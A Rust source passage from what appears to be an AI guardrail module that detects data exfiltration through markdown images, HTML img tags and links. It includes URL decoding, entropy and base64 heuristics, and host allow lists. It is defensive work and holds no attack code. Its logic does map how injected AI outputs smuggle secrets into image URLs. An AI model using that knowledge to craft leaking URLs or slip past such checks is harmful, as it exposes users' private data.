// SPDX-License-Identifier: Apache-2.0
// Copyright (C) 2026 Busbar Inc and contributors

//! `exfil.markdown`: markdown images, HTML images and links whose URL carries data (GUARDRAILS §4.3).
//!
//! The finding range is the whole image or link, so a strip action removes it. Params:
//! `{"allow_hosts": ["cdn.example.com"]}` exempts those hosts and their subdomains.

use std::borrow::Cow;
use std::collections::{HashMap, HashSet, VecDeque};

use url::Url;

use super::{ModFinding, ModuleInstance, OpenCx, ScanCx};

/// The module name.
pub const NAME: &str = "exfil_markdown";

/// Variant ids, as in `definitions/exfil.markdown/def.yaml`.
const IMAGE: &str = "image";
const HTML_IMG: &str = "html_img";
const LINK: &str = "link";

/// Where a URL was written, which decides how it is decoded before it is checked.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Syntax {
    /// A markdown destination: backslash escapes and `;`-terminated character references are decoded.
    Markdown,
    /// An autolink: character references only (backslash escapes do not work inside autolinks).
    Autolink,
    /// An HTML attribute value: character references, numeric ones also without `;`.
    Html,
}

// Bytes walked by the parts of a scan that must stay linear, for the work tests.
work_counter!(usize);

/// Longest link label (CommonMark allows 999 characters).
const MAX_LABEL: usize = 999;
const MAX_URL: usize = 4096;
/// The bytes of a truncated URL read to find its scheme and host.
const CUT_HEAD: usize = 256;
const MAX_TITLE: usize = 1024;
const MAX_PARAMS: usize = 8;
const MAX_QUERY: usize = 256;

struct Instance {
    allow: Vec<String>,
}

/// The `allow_hosts` param, each entry IDNA-normalised (lowercase punycode, no trailing dot) the way the `url`
/// crate spells the host it is compared with.
fn parse_allow(g: &str, params: &serde_json::Value) -> Result<Vec<String>, String> {
    crate::modules::parse_allow_hosts(g, params, "a bare host name", |s| {
        let h = s.trim_start_matches("*.").trim_end_matches('.');
        if h.is_empty()
            || h.bytes().any(|b| {
                b.is_ascii_whitespace() || matches!(b, b'/' | b':' | b'@' | b'?' | b'#' | b'\\')
            })
        {
            return None;
        }
        let u = Url::parse(&format!("http://{h}/")).ok()?;
        let h = u.host_str()?.trim_end_matches('.').to_ascii_lowercase();
        (!h.is_empty()).then_some(h)
    })
}

/// Open the module.
pub fn open(cx: &OpenCx<'_>) -> Result<Box<dyn ModuleInstance>, String> {
    let allow = parse_allow(cx.guardrail, cx.params)?;
    Ok(Box::new(Instance { allow }))
}

impl ModuleInstance for Instance {
    fn scans_unescaped_tool_call(&self) -> bool {
        true
    }
    fn scan(&self, text: &[u8], _cx: &ScanCx<'_>, out: &mut Vec<ModFinding>) {
        // Invalid UTF-8 (a stray byte, a window cut mid-character) is not a reason to skip the text: the
        // parsing below works on bytes, and an invalid byte in a URL is read as U+FFFD, as renderers do.
        let closes = bracket_pairs(text);
        // Each definition's URL is judged once, however many images refer to it.
        let mut defs = HashMap::new();
        for (label, (url, cut)) in definitions(text) {
            let hit = if cut {
                self.hit_cut(&url, Syntax::Markdown)
            } else {
                self.hit(&decode_refs(&url, Syntax::Markdown), false)
            };
            defs.insert(label, hit);
        }
        let stops = dest_stops(text, &closes);
        let mut doc = Doc {
            t: text,
            closes,
            defs,
            stops,
            tails: HashMap::new(),
            title_closers: None,
            dest_angles: HashSet::new(),
        };
        // Img tags are not restarted inside an earlier tag, so each byte is scanned by at most one tag.
        let mut tag_until = 0usize;
        let mut i = 0;
        while i < text.len() {
            let Some(off) = memchr::memchr2(b'[', b'<', &text[i..]) else {
                break;
            };
            i += off;
            if text[i] == b'[' {
                self.bracket(&mut doc, i, out);
            } else if !doc.dest_angles.contains(&i) {
                self.angle(text, i, &mut tag_until, out);
            }
            i += 1;
        }
    }
}

/// What a scan works out once per text.
struct Doc<'a> {
    /// The text.
    t: &'a [u8],
    /// The matching `]` of every `[`.
    closes: HashMap<usize, usize>,
    /// Reference definitions: normalised label to whether its URL carries data.
    defs: HashMap<String, bool>,
    /// Where the unbracketed inline destination starting at each position stops (see `dest_stops`).
    stops: HashMap<usize, usize>,
    /// The end of an inline image or link by the position its destination ends at (see `inline_tail`).
    tails: HashMap<usize, Option<usize>>,
    /// Lazily precomputed positions of unescaped title closers (`"`, `'`, `)`).
    title_closers: Option<TitleClosers>,
    /// Each `<` that opens the angle-bracket destination of a parsed image or link: part of that
    /// destination, not an autolink or a tag.
    dest_angles: HashSet<usize>,
}

struct TitleClosers {
    dquote: Vec<usize>,
    squote: Vec<usize>,
    rparen: Vec<usize>,
}

impl TitleClosers {
    fn build(t: &[u8]) -> Self {
        let mut dquote = Vec::new();
        let mut squote = Vec::new();
        let mut rparen = Vec::new();
        let mut k = 0usize;
        while k < t.len() {
            work(1);
            match t[k] {
                b'\\' => k += 2,
                b'"' => {
                    dquote.push(k);
                    k += 1;
                }
                b'\'' => {
                    squote.push(k);
                    k += 1;
                }
                b')' => {
                    rparen.push(k);
                    k += 1;
                }
                _ => k += 1,
            }
        }
        Self {
            dquote,
            squote,
            rparen,
        }
    }

    fn next_closer(&self, close: u8, from: usize, limit: usize) -> Option<usize> {
        let list = match close {
            b'"' => &self.dquote,
            b'\'' => &self.squote,
            _ => &self.rparen,
        };
        work(1);
        let idx = list.partition_point(|&pos| pos < from);
        list.get(idx).copied().filter(|&pos| pos < limit)
    }
}

impl Instance {
    /// Whether the (decoded) URL carries data and its host is not allowed. `truncated`: the URL was longer
    /// than this module reads, which is itself data-carrying, so only the scheme and host are checked.
    fn hit(&self, url: &str, truncated: bool) -> bool {
        work(url.len());
        suspicious(url, &self.allow, truncated)
    }

    /// Report the image or link over `start..end`.
    fn push(out: &mut Vec<ModFinding>, variant: &str, start: usize, end: usize) {
        out.push(ModFinding {
            variant: variant.to_owned(),
            start,
            end,
            confidence: if variant == LINK { 0.85 } else { 0.9 },
            decoded: false,
        });
    }

    /// Report the image or link when its URL, written in `syntax`, carries data.
    fn emit(
        &self,
        out: &mut Vec<ModFinding>,
        variant: &str,
        syntax: Syntax,
        span: (usize, usize),
        url: &str,
        truncated: bool,
    ) {
        let hit = if truncated {
            self.hit_cut(url, syntax)
        } else {
            self.hit(&decode_refs(url, syntax), false)
        };
        if hit {
            Self::push(out, variant, span.0, span.1);
        }
    }

    /// Whether a truncated URL (`raw`, written in `syntax`) is an http(s) URL whose host is not allowed. Only
    /// its scheme and host are judged, and they come first, so only its first `CUT_HEAD` bytes are read: cut
    /// destinations that overlap (`[](` repeated) each cost a constant instead of `MAX_URL`. When its
    /// authority runs past them the host is unknown, and the URL is judged by its scheme alone.
    fn hit_cut(&self, raw: &str, syntax: Syntax) -> bool {
        let mut k = raw.len().min(CUT_HEAD);
        while !raw.is_char_boundary(k) {
            k -= 1;
        }
        let head = &raw[..k];
        // Cut just after a raw `/`, `?`, or a `#` that is not part of a numeric character reference (`&#...`).
        // Neither a character reference nor a markdown escape spans `/` or `?`, so when the decoded prefix is
        // already an http(s) URL whose authority ends, it parses to the same scheme and host.
        let bytes = head.as_bytes();
        if let Some(p) = bytes.iter().enumerate().rposition(|(idx, &b)| {
            matches!(b, b'/' | b'?') || (b == b'#' && (idx == 0 || bytes[idx - 1] != b'&'))
        }) {
            let pre = decode_refs(&head[..=p], syntax);
            if http_like(&pre) && authority_ends(&pre) {
                return self.hit(&pre, true);
            }
        }
        work(head.len());
        let clean = strip_cut_tail(head, syntax);
        http_like_or_prefix(&decode_refs(clean, syntax))
    }

    /// `[` at `i`: an inline or reference image, or an inline link.
    fn bracket(&self, doc: &mut Doc<'_>, i: usize, out: &mut Vec<ModFinding>) {
        let t = doc.t;
        let image = i > 0 && t[i - 1] == b'!';
        let Some(&j) = doc.closes.get(&i) else {
            return;
        };
        let start = if image { i - 1 } else { i };
        match t.get(j + 1) {
            Some(b'(') => {
                if let Some((us, ue, end, cut)) =
                    parse_inline(t, j + 1, &doc.stops, &mut doc.tails, &mut doc.title_closers)
                {
                    if t[us - 1] == b'<' {
                        doc.dest_angles.insert(us - 1);
                    }
                    let v = if image { IMAGE } else { LINK };
                    // A cut destination is judged by its head only (see `hit_cut`).
                    let ue = if cut { ue.min(us + CUT_HEAD) } else { ue };
                    let url = String::from_utf8_lossy(&t[us..ue]);
                    self.emit(out, v, Syntax::Markdown, (start, end), &url, cut);
                    return;
                }
            }
            Some(b'[') if image => {
                if let Some(&k) = doc.closes.get(&(j + 1)) {
                    let label = if k == j + 2 {
                        &t[i + 1..j]
                    } else {
                        &t[j + 2..k]
                    };
                    if ref_hit(&doc.defs, label) {
                        Self::push(out, IMAGE, start, k + 1);
                    }
                    return;
                }
            }
            _ => {}
        }
        // Not an inline destination or a full or collapsed reference: CommonMark reads `![label]` as a
        // shortcut reference (`![a](not a link)` with `[a]: url` is the image of `url`, then the text).
        if image && ref_hit(&doc.defs, &t[i + 1..j]) {
            Self::push(out, IMAGE, start, j + 1);
        }
    }

    /// `<` at `i`: an HTML img tag or an autolink. `tag_until`: the end of the last img tag scanned (an img
    /// tag inside it is part of its attributes, as in a browser).
    fn angle(&self, t: &[u8], i: usize, tag_until: &mut usize, out: &mut Vec<ModFinding>) {
        let rest = &t[i + 1..];
        // The HTML tree builder turns an `image` start tag into `img` (WHATWG 13.2.6.4.7).
        let tag_name = |name: &[u8]| {
            let n = name.len();
            rest.len() > n
                && rest[..n].eq_ignore_ascii_case(name)
                && (is_html_ws(rest[n]) || rest[n] == b'/')
        };
        let name_len = if tag_name(&b"img"[..]) {
            3
        } else if tag_name(&b"image"[..]) {
            5
        } else {
            0
        };
        if name_len > 0 {
            if i < *tag_until {
                return;
            }
            let end = tag_end(t, i);
            *tag_until = end.unwrap_or(t.len());
            let Some(end) = end else {
                return;
            };
            if img_urls(&t[i + 1 + name_len..end - 1])
                .iter()
                .any(|u| self.hit(u, false))
            {
                Self::push(out, HTML_IMG, i, end);
            }
            return;
        }
        let lower_http = rest.len() > 8
            && (rest[..7].eq_ignore_ascii_case(b"http://")
                || rest[..8].eq_ignore_ascii_case(b"https://"));
        if lower_http {
            // No length cap: the scan stops at the next `<`, so autolink scans never overlap.
            for (k, &c) in rest.iter().enumerate() {
                if c == b'>' {
                    let url = String::from_utf8_lossy(&rest[..k]);
                    self.emit(out, LINK, Syntax::Autolink, (i, i + 1 + k + 1), &url, false);
                    return;
                }
                if c.is_ascii_whitespace() || c == b'<' {
                    return;
                }
            }
        }
    }
}

/// Whether the reference label `l` (the text between its brackets) names a definition whose URL carries
/// data. A CommonMark label holds no unescaped bracket; the walk stops at the first one, so the walks of all
/// labels in a text start after distinct `[` and never overlap, and only a label without one is normalised.
fn ref_hit(defs: &HashMap<String, bool>, l: &[u8]) -> bool {
    if defs.is_empty() {
        return false;
    }
    let mut k = 0;
    while k < l.len() {
        match l[k] {
            b'\\' => k += 1,
            b'[' | b']' => {
                work(k);
                return false;
            }
            _ => {}
        }
        k += 1;
    }
    work(l.len());
    defs.get(&norm_label(l)).copied().unwrap_or(false)
}

/// The `]` matching the `[` at `open`, within `max` bytes.
fn match_bracket(t: &[u8], open: usize, max: usize) -> Option<usize> {
    let mut depth = 1usize;
    let mut k = open + 1;
    let limit = t.len().min(open + 1 + max);
    while k < limit {
        match t[k] {
            b'\\' => k += 1,
            b'[' => depth += 1,
            b']' => {
                depth -= 1;
                if depth == 0 {
                    return Some(k);
                }
            }
            _ => {}
        }
        k += 1;
    }
    None
}

/// The matching `]` of every `[` in the text, in one linear pass (backslash escapes honoured). Image and link
/// text has no length limit, so the match is not capped.
fn bracket_pairs(t: &[u8]) -> HashMap<usize, usize> {
    let mut m = HashMap::new();
    let mut stack: Vec<usize> = Vec::new();
    let mut k = 0;
    while k < t.len() {
        match t[k] {
            b'\\' => k += 1,
            b'[' => stack.push(k),
            b']' => {
                if let Some(o) = stack.pop() {
                    m.insert(o, k);
                }
            }
            _ => {}
        }
        k += 1;
    }
    m
}

fn is_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\r')
}

/// Whitespace between the parts of an HTML tag (WHATWG 13.2.5: tab, line feed, form feed, space; a carriage
/// return is read as a line feed).
fn is_html_ws(b: u8) -> bool {
    matches!(b, b' ' | b'\t' | b'\n' | b'\x0c' | b'\r')
}

/// Where the unbracketed inline destination starting at each candidate position stops: the position the
/// walk in `parse_inline` would end at (whitespace or a control byte, a `)` that closes no `(` opened in the
/// destination, `MAX_URL` bytes, or the end of the text). One pass for all candidates, so destinations that
/// overlap (`[](` repeated) share the walk instead of each walking up to `MAX_URL` bytes.
fn dest_stops(t: &[u8], closes: &HashMap<usize, usize>) -> HashMap<usize, usize> {
    let mut starts: Vec<usize> = Vec::new();
    for &j in closes.values() {
        if t.get(j + 1) != Some(&b'(') {
            continue;
        }
        let mut p = j + 2;
        while p < t.len() && is_ws(t[p]) {
            p += 1;
        }
        if p < t.len() && t[p] != b'<' {
            starts.push(p);
        }
    }
    let mut stops = HashMap::with_capacity(starts.len());
    if starts.is_empty() {
        return stops;
    }
    starts.sort();
    starts.dedup();
    // Open destinations and the parenthesis depth (relative to `d`) at their start, oldest first. A `)` at
    // the depth a destination started at closes it, so the depths never decrease from front to back.
    let mut pending: VecDeque<(usize, i64)> = VecDeque::new();
    let mut d = 0i64;
    let mut next = 0usize;
    let mut x = 0usize;
    loop {
        if pending.is_empty() {
            // Nothing open: go to the next start. A start never follows a backslash (it follows `(` or
            // whitespace), so the escape pairing from there is the one its own walk sees.
            let Some(&s) = starts.get(next) else {
                break;
            };
            x = x.max(s);
        }
        while let Some(&s) = starts.get(next) {
            if s > x {
                break;
            }
            // A start skipped by an escape (not expected) is left to `parse_inline`'s own walk.
            if s == x {
                pending.push_back((s, d));
            }
            next += 1;
        }
        while let Some(&(s, _)) = pending.front() {
            if x - s < MAX_URL {
                break;
            }
            stops.insert(s, x);
            pending.pop_front();
        }
        if pending.is_empty() {
            continue;
        }
        if x >= t.len() {
            for (s, _) in pending.drain(..) {
                stops.insert(s, x);
            }
            continue;
        }
        work(1);
        let c = t[x];
        if is_ws(c) || c < 0x20 {
            for (s, _) in pending.drain(..) {
                stops.insert(s, x);
            }
        } else if c == b'\\' {
            x += 2;
            continue;
        } else if c == b'(' {
            d += 1;
        } else if c == b')' {
            while let Some(&(s, sd)) = pending.back() {
                if sd != d {
                    break;
                }
                stops.insert(s, x);
                pending.pop_back();
            }
            d -= 1;
        }
        x += 1;
    }
    stops
}

/// Parse `(dest "title")` starting at the `(`. Returns (dest start, dest end, end after `)`, truncated). A
/// destination longer than `MAX_URL` is cut there and returned as truncated, with the image ending at the cut;
/// a title longer than `MAX_TITLE` ends the image at the cut. Neither makes the image disappear. `stops` and
/// `tails` (see `dest_stops`, `inline_tail`) keep overlapping destinations from being walked again.
fn parse_inline(
    t: &[u8],
    open: usize,
    stops: &HashMap<usize, usize>,
    tails: &mut HashMap<usize, Option<usize>>,
    title_closers: &mut Option<TitleClosers>,
) -> Option<(usize, usize, usize, bool)> {
    let mut p = open + 1;
    let ws_start = p;
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    work(p - ws_start);
    let (us, ue);
    if t.get(p) == Some(&b'<') {
        us = p + 1;
        // Stops at the next unescaped `<`, so angle-bracket destinations never overlap. A backslash-escaped
        // `<` or `>` is part of the destination (CommonMark).
        let mut k = us;
        while k < t.len() && k - us < MAX_URL && t[k] != b'>' && t[k] != b'\n' && t[k] != b'<' {
            if t[k] == b'\\' && k + 1 < t.len() && t[k + 1] != b'\n' {
                k += 2;
            } else {
                k += 1;
            }
        }
        work(k - us);
        if k - us >= MAX_URL && k < t.len() {
            return Some((us, k, k, true));
        }
        if t.get(k) != Some(&b'>') {
            return None;
        }
        ue = k;
        p = k + 1;
    } else {
        us = p;
        if let Some(&e) = stops.get(&us) {
            p = e;
        } else {
            let mut depth = 0usize;
            while p < t.len() && p - us < MAX_URL {
                work(1);
                let c = t[p];
                if is_ws(c) || c < 0x20 {
                    break;
                }
                if c == b'\\' {
                    p += 2;
                    continue;
                }
                if c == b'(' {
                    depth += 1;
                } else if c == b')' {
                    if depth == 0 {
                        break;
                    }
                    depth -= 1;
                }
                p += 1;
            }
        }
        if p > t.len() || p == us {
            return None;
        }
        if p - us >= MAX_URL && p < t.len() {
            return Some((us, p, p, true));
        }
        ue = p;
    }
    if let Some(&end) = tails.get(&p) {
        return end.map(|e| (us, ue, e, false));
    }
    let end = inline_tail(t, p, title_closers);
    tails.insert(p, end);
    end.map(|e| (us, ue, e, false))
}

/// The end (after `)`) of an inline image or link whose destination ends at `p`: optional whitespace, an
/// optional title, optional whitespace, then `)`. A title longer than `MAX_TITLE` ends the image at the cut.
/// It depends only on `p`, so a scan works it out once per position.
fn inline_tail(t: &[u8], mut p: usize, title_closers: &mut Option<TitleClosers>) -> Option<usize> {
    let from = p;
    while p < t.len() && is_ws(t[p]) {
        p += 1;
    }
    work(p - from);
    if let Some(&q) = t.get(p) {
        if q == b'"' || q == b'\'' || q == b'(' {
            let close = if q == b'(' { b')' } else { q };
            let limit = t.len().min(p + 1 + MAX_TITLE);
            let tc = title_closers.get_or_insert_with(|| TitleClosers::build(t));
            match tc.next_closer(close, p + 1, limit) {
                Some(c) => {
                    p = c + 1;
                    let ws_from = p;
                    while p < t.len() && is_ws(t[p]) {
                        p += 1;
                    }
                    work(p - ws_from);
                }
                None if limit < t.len() => return Some(limit),
                None => return None,
            }
        }
    }
    if t.get(p) == Some(&b')') {
        Some(p + 1)
    } else {
        None
    }
}

/// HTML tokenizer states inside a start tag (WHATWG 13.2.5), as far as they decide where the tag ends.
#[derive(Clone, Copy)]
enum TagState {
    /// The tag name.
    Name,
    /// Before an attribute name (also after a quoted value and after `/`).
    BeforeAttr,
    /// An attribute name: `=` here starts its value; quotes are ordinary.
    Attr,
    /// Whitespace after an attribute name.
    AfterAttr,
    /// After `=`, before the value: only here does a quote open a quoted value.
    BeforeValue,
    /// A value quoted with this byte.
    Quoted(u8),
    /// An unquoted value: runs to whitespace or `>`; quotes and `=` are ordinary.
    Unquoted,
}

/// The end (exclusive) of the HTML tag starting at `<` at `i`, honouring quoted attribute values. As in the
/// HTML tokenizer, a quote opens a value only right after an attribute name's `=` (and optional whitespace);
/// in a tag or attribute name, an unquoted value, or a leading `=`, it is an ordinary character. `None` when
/// the text ends inside the tag.
fn tag_end(t: &[u8], i: usize) -> Option<usize> {
    let mut st = TagState::Name;
    let mut k = i + 1;
    while k < t.len() {
        let c = t[k];
        if c == b'>' && !matches!(st, TagState::Quoted(_)) {
            return Some(k + 1);
        }
        st = match st {
            TagState::Name | TagState::BeforeAttr if is_html_ws(c) || c == b'/' => {
                TagState::BeforeAttr
            }
            TagState::Name => TagState::Name,
            // A `=` here starts an attribute name.
            TagState::BeforeAttr => TagState::Attr,
            TagState::Attr if is_html_ws(c) => TagState::AfterAttr,
            TagState::Attr if c == b'/' => TagState::BeforeAttr,
            TagState::Attr | TagState::AfterAttr if c == b'=' => TagState::BeforeValue,
            TagState::Attr => TagState::Attr,
            TagState::AfterAttr if is_html_ws(c) => TagState::AfterAttr,
            TagState::AfterAttr if c == b'/' => TagState::BeforeAttr,
            TagState::AfterAttr => TagState::Attr,
            TagState::BeforeValue if is_html_ws(c) => TagState::BeforeValue,
            TagState::BeforeValue if c == b'"' || c == b'\'' => TagState::Quoted(c),
            TagState::BeforeValue => TagState::Unquoted,
            TagState::Quoted(q) if c == q => TagState::BeforeAttr,
            TagState::Quoted(q) => TagState::Quoted(q),
            TagState::Unquoted if is_html_ws(c) => TagState::BeforeAttr,
            TagState::Unquoted => TagState::Unquoted,
        };
        k += 1;
    }
    None
}

/// The URLs an img tag makes the browser fetch, decoded: its `src` value and each candidate URL of its
/// `srcset` value (the first of each attribute counts, as in HTML).
fn img_urls(attrs: &[u8]) -> Vec<String> {
    let mut urls = Vec::new();
    let (mut src, mut srcset) = (false, false);
    let mut p = 0;
    while p < attrs.len() {
        while p < attrs.len() && (is_html_ws(attrs[p]) || attrs[p] == b'/') {
            p += 1;
        }
        let ns = p;
        // A `=` that starts an attribute name is part of the name (HTML tokenizer).
        if attrs.get(p) == Some(&b'=') {
            p += 1;
        }
        while p < attrs.len() && !is_html_ws(attrs[p]) && attrs[p] != b'=' && attrs[p] != b'/' {
            p += 1;
        }
        let name = &attrs[ns..p];
        while p < attrs.len() && is_html_ws(attrs[p]) {
            p += 1;
        }
        if attrs.get(p) != Some(&b'=') {
            continue;
        }
        p += 1;
        while p < attrs.len() && is_html_ws(attrs[p]) {
            p += 1;
        }
        let (vs, ve);
        match attrs.get(p) {
            Some(&q) if q == b'"' || q == b'\'' => {
                vs = p + 1;
                let k = memchr::memchr(q, &attrs[vs..]).map_or(attrs.len(), |k| vs + k);
                ve = k;
                p = (k + 1).min(attrs.len());
            }
            Some(_) => {
                vs = p;
                while p < attrs.len() && !is_html_ws(attrs[p]) {
                    p += 1;
                }
                ve = p;
            }
            None => break,
        }
        // An invalid byte is read as U+FFFD, as the browser reads it.
        let raw = || String::from_utf8_lossy(&attrs[vs..ve]);
        if !src && name.eq_ignore_ascii_case(b"src") {
            src = true;
            let v = raw();
            urls.push(decode_refs(&v, Syntax::Html).into_owned());
        } else if !srcset && name.eq_ignore_ascii_case(b"srcset") {
            srcset = true;
            let v = raw();
            srcset_urls(&decode_refs(&v, Syntax::Html), &mut urls);
        }
    }
    urls
}

/// The URL of each candidate in a `srcset` value: candidates are separated by commas, and each is a URL (a
/// run of non-whitespace; trailing commas end the candidate) followed by optional descriptors.
fn srcset_urls(v: &str, urls: &mut Vec<String>) {
    let mut rest = v;
    loop {
        rest = rest.trim_start_matches(|c: char| c.is_ascii_whitespace() || c == ',');
        if rest.is_empty() {
            return;
        }
        let n = rest
            .find(|c: char| c.is_ascii_whitespace())
            .unwrap_or(rest.len());
        let (url, after) = rest.split_at(n);
        let bare = url.trim_end_matches(',');
        urls.push(String::from(bare));
        rest = if bare.len() < url.len() {
            after
        } else {
            // Descriptors run to the next comma.
            after.find(',').map_or("", |k| &after[k + 1..])
        };
    }
}

/// A reference label normalised as CommonMark matches labels: Unicode case fold, whitespace collapsed.
fn norm_label(l: &[u8]) -> String {
    let s = String::from_utf8_lossy(l);
    s.split_whitespace()
        .map(case_fold)
        .collect::<Vec<_>>()
        .join(" ")
}

/// Full Unicode case fold, per character: lowercase, then uppercase and lowercase again, so the forms the
/// fold merges but lowercasing keeps apart (`ß`/`ẞ` and `ss`, final `ς` and `σ`, `ſ` and `s`, ligatures)
/// meet. Dotless `ı`, which the fold keeps apart from `i`, is kept as it is.
fn case_fold(w: &str) -> String {
    let mut out = String::with_capacity(w.len());
    for c in w.chars() {
        if c == '\u{131}' {
            out.push(c);
            continue;
        }
        for l in c.to_lowercase() {
            for u in l.to_uppercase() {
                out.extend(u.to_lowercase());
            }
        }
    }
    out
}

/// Where a reference definition may start in `line`: after indentation and any blockquote (`>`) or list item
/// (`-`, `+`, `*`, `1.`, `1)`) markers, since a definition may sit inside either container.
fn def_start(line: &[u8]) -> usize {
    let mut p = 0;
    loop {
        while p < line.len() && (line[p] == b' ' || line[p] == b'\t') {
            p += 1;
        }
        let spaced = |k: usize| matches!(line.get(k), Some(b' ' | b'\t'));
        match line.get(p) {
            Some(b'>') => p += 1,
            Some(b'-' | b'+' | b'*') if spaced(p + 1) => p += 2,
            Some(b'0'..=b'9') => {
                let n = line[p..]
                    .iter()
                    .take(10)
                    .take_while(|b| b.is_ascii_digit())
                    .count();
                if n <= 9 && matches!(line.get(p + n), Some(b'.' | b')')) && spaced(p + n + 1) {
                    p += n + 2;
                } else {
                    return p;
                }
            }
            _ => return p,
        }
    }
}

/// Where a definition's continuation line starts: after indentation and any blockquote markers.
fn continuation_start(line: &[u8]) -> usize {
    let mut p = 0;
    while p < line.len() && matches!(line[p], b' ' | b'\t' | b'>') {
        p += 1;
    }
    p
}

/// Reference definitions (`[label]: url`) in the text: normalised label to (URL, truncated). The URL may
/// start on the next line (CommonMark allows one line ending after the `:`). A URL longer than `MAX_URL` is
/// cut there and marked truncated, as inline destinations are.
fn definitions(t: &[u8]) -> HashMap<String, (String, bool)> {
    let mut m = HashMap::new();
    if memchr::memmem::find(t, b"]:").is_none() {
        return m;
    }
    let mut lines = t.split(|&b| b == b'\n').peekable();
    while let Some(line) = lines.next() {
        let p = def_start(line);
        if line.get(p) != Some(&b'[') {
            continue;
        }
        let Some(j) = match_bracket(line, p, MAX_LABEL) else {
            continue;
        };
        if line.get(j + 1) != Some(&b':') {
            continue;
        }
        let label = &line[p + 1..j];
        let mut rest = &line[j + 2..];
        let mut q = 0;
        while q < rest.len() && is_ws(rest[q]) {
            q += 1;
        }
        if q == rest.len() {
            let Some(&next) = lines.peek() else {
                continue;
            };
            rest = next;
            q = continuation_start(rest);
        }
        let (us, ue);
        if rest.get(q) == Some(&b'<') {
            us = q + 1;
            let Some(k) = memchr::memchr(b'>', &rest[us..]) else {
                continue;
            };
            ue = us + k;
        } else {
            us = q;
            let mut k = q;
            while k < rest.len() && !is_ws(rest[k]) {
                k += 1;
            }
            ue = k;
        }
        if ue > us {
            let cut = ue - us > MAX_URL;
            // An invalid byte is read as U+FFFD, as in inline destinations.
            let u = String::from_utf8_lossy(&rest[us..ue.min(us + MAX_URL)]);
            if !u.is_empty() {
                m.entry(norm_label(label))
                    .or_insert_with(|| (u.into_owned(), cut));
            }
        }
    }
    m
}

fn shannon(b: &[u8]) -> f32 {
    if b.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    for &c in b {
        counts[c as usize] += 1;
    }
    let n = b.len() as f32;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f32 / n;
            -p * p.log2()
        })
        .sum()
}

/// A base64-, base64url- or hex-looking token of at least `min` characters.
fn datalike(s: &str, min: usize) -> bool {
    let s = s.trim_end_matches('=');
    let b = s.as_bytes();
    if b.len() < min {
        return false;
    }
    let (mut up, mut lo, mut dg) = (false, false, false);
    let mut dashes = 0usize;
    for &c in b {
        match c {
            b'A'..=b'Z' => up = true,
            b'a'..=b'z' => lo = true,
            b'0'..=b'9' => dg = true,
            b'-' => dashes += 1,
            b'+' | b'/' | b'_' => {}
            _ => return false,
        }
    }
    if b.len() >= 32 && b.iter().all(u8::is_ascii_hexdigit) {
        return true;
    }
    up && lo && dg && dashes * 6 <= b.len() && shannon(b) >= 3.5
}

fn value_suspicious(v: &str) -> bool {
    v.len() >= 64 || datalike(v, 24) || (v.len() >= 32 && v.contains(' '))
}

/// Decode what a renderer decodes in a URL before fetching it: HTML character references (`&#58;`, `&#x3a;`,
/// `&amp;`, `&colon;`…) and, in a markdown destination, backslash escapes of ASCII punctuation (`\.` is `.`).
/// In an HTML attribute value a numeric reference needs no `;`. Borrowed when there is nothing to decode.
fn decode_refs(s: &str, syntax: Syntax) -> Cow<'_, str> {
    let escapes = syntax == Syntax::Markdown;
    let special = |b: u8| b == b'&' || (escapes && b == b'\\');
    let first = if escapes {
        memchr::memchr2(b'&', b'\\', s.as_bytes())
    } else {
        memchr::memchr(b'&', s.as_bytes())
    };
    let Some(first) = first else {
        return Cow::Borrowed(s);
    };
    let html = syntax == Syntax::Html;
    let mut out = String::with_capacity(s.len());
    out.push_str(&s[..first]);
    let mut rest = &s[first..];
    while let Some(p) = rest.bytes().position(special) {
        out.push_str(&rest[..p]);
        rest = &rest[p..];
        if rest.as_bytes()[0] == b'\\' {
            match rest.as_bytes().get(1) {
                Some(&c) if c.is_ascii_punctuation() => {
                    out.push(char::from(c));
                    rest = &rest[2..];
                }
                // Before anything else a backslash is literal.
                _ => {
                    out.push('\\');
                    rest = &rest[1..];
                }
            }
            continue;
        }
        match char_ref(rest, html) {
            Some((c, n)) => {
                out.push(c);
                rest = &rest[n..];
            }
            None => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    Cow::Owned(out)
}

/// The character a `;`-terminated reference at the start of `s` (which starts with `&`) stands for, and the
/// reference's length. Named references cover those that can spell or hide URL syntax. With `html`, a numeric
/// reference may also end at its first non-digit, as the HTML tokenizer reads attribute values.
fn char_ref(s: &str, html: bool) -> Option<(char, usize)> {
    if html {
        if let Some(r) = s.strip_prefix("&#") {
            let (hex, digits) = match r.strip_prefix(['x', 'X']) {
                Some(h) => (true, h),
                None => (false, r),
            };
            let n = digits
                .bytes()
                .take_while(|b| {
                    if hex {
                        b.is_ascii_hexdigit()
                    } else {
                        b.is_ascii_digit()
                    }
                })
                .count();
            if n == 0 {
                return None;
            }
            let v = u32::from_str_radix(&digits[..n], if hex { 16 } else { 10 }).ok()?;
            let c = char::from_u32(v)?;
            let semi = usize::from(digits.as_bytes().get(n) == Some(&b';'));
            return Some((c, s.len() - digits.len() + n + semi));
        }
    }
    let semi = s.bytes().take(34).position(|b| b == b';')?;
    let body = &s[1..semi];
    let c = if let Some(num) = body.strip_prefix('#') {
        // Digits only: `from_str_radix` and `parse` would also take a leading `+`, which no renderer reads.
        let v = match num.strip_prefix(['x', 'X']) {
            Some(h) if h.bytes().all(|b| b.is_ascii_hexdigit()) => {
                u32::from_str_radix(h, 16).ok()?
            }
            None if num.bytes().all(|b| b.is_ascii_digit()) => num.parse::<u32>().ok()?,
            _ => return None,
        };
        char::from_u32(v)?
    } else {
        // Every HTML named reference for a tab, a line feed or ASCII punctuation: the URL parser strips tabs
        // and line feeds, and an undecoded `&...;` would read as a parameter separator.
        match body {
            "Tab" => '\t',
            "NewLine" => '\n',
            "excl" => '!',
            "quot" | "QUOT" => '"',
            "num" => '#',
            "dollar" => '$',
            "percnt" => '%',
            "amp" | "AMP" => '&',
            "apos" => '\'',
            "lpar" => '(',
            "rpar" => ')',
            "ast" | "midast" => '*',
            "plus" => '+',
            "comma" => ',',
            "period" => '.',
            "sol" => '/',
            "colon" => ':',
            "semi" => ';',
            "lt" | "LT" => '<',
            "equals" => '=',
            "gt" | "GT" => '>',
            "quest" => '?',
            "commat" => '@',
            "lsqb" | "lbrack" => '[',
